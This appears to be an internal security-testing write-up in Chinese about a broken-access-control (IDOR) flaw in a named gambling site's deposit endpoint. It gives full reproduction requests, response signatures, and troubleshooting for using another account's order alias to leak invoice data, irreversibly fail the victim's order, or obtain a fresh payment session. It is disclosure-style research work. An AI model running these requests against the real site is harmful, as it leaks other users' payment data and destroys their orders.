## 链路定性

`POST /{locale}/user/wallet/deposit` 的 alias 解析分支上，**两条非 corefy_iframe 通道均不校验 Authorization 归属**（broken access control / IDOR）：

| 通道 | alias 形态 | 跨账号请求（A 的 Bearer + B 的 alias）的实际结果 | 受害者本地账本 |
|---|---|---|---|
| corefy_googlepay | `EG_<login>#<oid>` | 200 / 3543B：`UNKNOWN_ERROR` 包裹 `409 - {…payment-invoices…}`，回吐受害者**完整 Corefy 发票**（cpi、可支付 flow_data.action、hpp_url、merchant 账户、return_urls/callback_url、账号级出入金画像 metadata）；**读即写**：受害者 pending 单随即不可逆翻 `error` | 订单被翻 error（吸收态） |
| impaya_ag | `EG_<login>_<oid>` | 200 / 152B，**无 error 块**：`result.url` 是一张**与受害者建单时不同的全新可支付 PSP session URL**，直接下发给调用方 | 逐字节不变（仍 pending） |

与既有条目 kb#545（corefy_iframe `#` 通道 → 纯 DoS 定性）**同根因、不同通道、不同危害面**：本条是通道扩展，并新增「为他人订单签发支付入口」这一类写行为。

## 前置条件

1. 两个自建低权限账号：受害者 B（需先建成一张真实 pending 充值单）+ 验证者 A；两者 `kyc_verified=false` / `withdraw_allowed=0` / `balance=0` 均不影响成立。
2. 固定头：`x-origin: https://ego.games`、`x-tz: -60`、`Content-Type: application/json`；`--noproxy '*'` 直连，串行 pacing ≥4s。
3. `#` 通道：A、B 均能调 corefy_googlepay（base 桶即可）。
4. `_` 通道：**受害者账号必须属 btag 桶**，否则 impaya_ag 回 `400 Method Apple/Google Pay not found!`。
5. 需知道受害者 login 与其 pending 单 order_id（order_id 为全站连续整数序列，可与 login 组合枚举）。

## 复现请求

### P0 基线①：受害者经 corefy_googlepay 建单

```
POST /en-ie/user/wallet/deposit
Authorization: Bearer <B 的 JWT>
Content-Type: application/json
x-origin: https://ego.games
x-tz: -60

{"amount":20,"deposit_currency":"EUR","deposit_country":"IE","paymethod":"corefy_googlepay"}
```

→ `200 / 370B`
```json
{"result":{"url":"https://<PSP_GATE>/payment/form/init/<token>","method":"GET","post":{},
 "cpi":"cpi_<id>","amount":20,"currency":"EUR","pkey":"pk_live_<...>",
 "base_url":"https://<PSP_HOST>/hpp/","alias":"EG_<B_LOGIN>#<OID>"}}
```

B 自查 `/user/history/finance`（`{"type":"deposit","period":"specific","datefrom":"2026-01-01","dateto":"2026-12-31"}`）→ `200/331B`，该单 `status:"pending"`。

### P1 ★核心阳性①：`#` 通道跨账号读（同时构成写）

```
POST /en-ie/user/wallet/deposit
Authorization: Bearer <A 的 JWT>        ← 与受害者无关的身份
Content-Type: application/json
x-origin: https://ego.games
x-tz: -60

{"amount":20,"deposit_currency":"EUR","deposit_country":"IE","paymethod":"corefy_googlepay","alias":"EG_<B_LOGIN>#<OID>"}
```

→ `200 / 3543B`（**非 403、非 5000009、非 2000501**）
```json
{"error":{"code":"UNKNOWN_ERROR","message":"409 - {\"data\":{\"type\":\"payment-invoices\",\"id\":\"cpi_<id>\",
 \"attributes\":{\"status\":\"process_pending\",\"amount\":20,\"currency\":\"EUR\",
  \"reference_id\":\"EG_<B_LOGIN>#<OID>\",\"description\":\"Deposit: EG_<B_LOGIN>#<OID>\",
  \"metadata\":{\"WL\":0,\"sumsub\":0,\"kycStatus\":false,\"depositsCnt\":0,\"depositsAmount\":0,
                \"withdrawalsCnt\":0,\"withdrawalsAmount\":0},
  \"flow_data\":{\"action\":\"https://<PSP_GATE>/payment/form/init/<token>\"},
  \"return_urls\":{\"pending\":\"https://ego.games/<LOCALE>/payment/pending?alias=EG_%3CB_LOGIN%3E%23<OID>\"},
  \"callback_url\":\"https://<CORE_BACKEND>/corefy/callback\",
  \"hpp_url\":\"https://<PSP_HOST>/redirect/hpp/?cpi=cpi_<id>\",
  \"original_data\":{\"provider_code\":\"<PROVIDER>\",\"merchant_account_name\":\"<MERCHANT_ACCOUNT>\",
                    \"merchant_account_id\":\"ma_<id>\",\"original_merchant_account_id\":\"coma_<id>\"}}}}"}
```

泄露项：cpi、**可支付 HPP 会话**（`flow_data.action` + `hpp_url`）、merchant 账户与 provider_code、return_urls/callback_url、**账号级出入金画像 metadata**、WL 桶标记。

### P2 ★读即写（同一跨账号请求已破坏受害者订单）

```
POST /en-ie/user/wallet/status        （Bearer = B 自己）
{"order_id":"<OID>"}
```
→ `200 / 29B` `{"result":{"status":"error"}}`

B 侧 finance 复核：该行 `status=error`，`total` 不增（无新行）→ pending→error **不可逆翻转**，与 kb#545 / corefy_iframe 同机理。

### P3 基线②：受害者经 impaya_ag 建单（`_` 形态）

```
POST /en-ie/user/wallet/deposit
Authorization: Bearer <B 的 JWT>
{"amount":20,"deposit_currency":"EUR","deposit_country":"IE","paymethod":"impaya_ag"}
```
→ `200 / 152B`
```json
{"result":{"url":"https://<PSP_HOST>/api/session/<S1>","alias":"EG_<B_LOGIN>_<OID>","method":"GET","post":{}}}
```
B 侧 finance：该单 `status=pending`。

### P4 ★核心阳性②：`_` 通道跨账号——为他人订单签发新支付 session

```
POST /en-ie/user/wallet/deposit
Authorization: Bearer <A 的 JWT>        ← 与受害者无关的身份
{"amount":20,"deposit_currency":"EUR","deposit_country":"IE","paymethod":"impaya_ag","alias":"EG_<B_LOGIN>_<OID>"}
```
→ `200 / 152B`（**无 error 块，不是 409 固化快照**）
```json
{"result":{"url":"https://<PSP_HOST>/api/session/<S2>","alias":"EG_<B_LOGIN>_<OID>","method":"GET","post":{}}}
```
`<S2> != <S1>` → 服务端为**他人订单**新建了一张 PSP session，并把可用 URL 直接下发给调用方 A。
B 侧 finance 复核：与动作前逐字节完全相同（`total` 不变、`status=pending`）→ 该通道不改受害者本地账本行。

> 判读注意：impaya 为 AP/GP 通道，未付款自然回执即可落 `decline`，**不得把 decline 归因为 A 的跨账号动作**；本轮无证据区分来源。

### P5 阴性/分层对照（证明不是全线缺校验）

1. **status 接口有归属校验**：A 用自己的 Bearer 读 B 的 `order_id` → `200 / 65B`
   `{"error":{"code":2000501,"message":"Operation is not available"}}`
2. **不向调用方记账**：A 侧 finance 全量只有 A 自有历史单，零 B 订单 —— 跨账号请求后订单仍挂 alias 前缀方账本。
3. **语法层自洽校验在位**（两语法互不认账）：
   - `paymethod=corefy_googlepay` + `alias="EG_<B_LOGIN>_<OID>"`
   - `paymethod=impaya_ag` + `alias="EG_<B_LOGIN>#<OID>"`
   
   两格均 `200 / 61B`（同一 md5）`{"error":{"code":5000009,"message":"Transaction not found!"}}`
   → `#` 分支只解析 `#` 形态、`_` 分支只解析 `_` 形态；缺的只是归属校验，不是格式校验。

## 判据汇总（按字节数 + md5 分流，避免误判）

| 场景 | 期望 | 说明 |
|---|---|---|
| `#` 跨账号（正） | 200 / ~3543B / `UNKNOWN_ERROR` + `409 - {…payment-invoices…}` | 非 403 / 非 5000009 / 非 2000501 |
| `#` 跨语法（负） | 200 / 61B / 5000009 | 语法不匹配 |
| `#` 订单不存在/已消费 | 200 / 61B / 5000009 | 换新单重测，别判「无漏洞」 |
| `_` 跨账号（正） | 200 / ~152B / 无 error 块，返回**新** session URL | 与受害者建单时 session 不同 |
| `_` 非 btag 桶账号 | 400 / `Method Apple/Google Pay not found!` | 换桶或换受害者 |
| status 跨账号（负） | 200 / 65B / 2000501 | 归属校验在位 |

## 失败时的常见原因

1. **alias 形态与 paymethod 串族** → 必回 `5000009`；`#` 只配 corefy_*，`_` 只配 impaya_*/settle*。
2. **body 只带 alias 不带完整 deposit 参数**（amount/deposit_currency/deposit_country）→ 回 `1000120`，不触发跨账号分支。
3. **目标单已非 pending / 发票已消费** → 二次跨读 `5000009`，换一张新单重测。
4. **`_` 通道受害者不在 btag 桶** → `400 Method Apple/Google Pay not found!`。
5. **缺 `x-origin` / `x-tz` 或走了代理** → 路由错、403 或响应形态被边缘改写，产生假阴性；必须 `--noproxy '*'` 直连。
6. 需要先确认目标 locale 前缀（如 `en-ie`）与站点实际一致。

## 边界与不可过度声称

- 未访问任何 `hpp_url`/PSP/第三方域、未做真实支付：**impaya 新 session 是否可完成真实支付未兑现验证**，不得据此声称已完成上分。
- corefy_googlepay 侧只观测到「受害者订单被翻 error + 发票泄露」，**无可支配余额**（error 不计充值统计、balance 恒 0、withdraw_allowed=0）→ 资金面定性仍是 DoS + 信息泄露，非上分链。
- impaya 侧跨账号动作不改受害者账本，也未观测到资金流动。
- 不涉及后台管理权限 / SSH / SQL 执行。

## 对历史认知的订正

早期「`_` 形态 alias 在 JWT 守卫层必 403」不成立：该 403 仅 `settlepay_*` 通道特有；`impaya_ag` 的 `_` 形态可正常建单并跨账号签发 session。后续测试勿以旧结论跳过 `_` 通道。

## 证伪条件（将来复测）

① alias 解析开始比对 Bearer 归属（跨账号请求返 403/2000501）；② impaya 跨账号不再返回新 session（返原 session 或 409）；③ status 接口放开归属校验或 deposit 分支行为变更。任一成立则本条链路失效。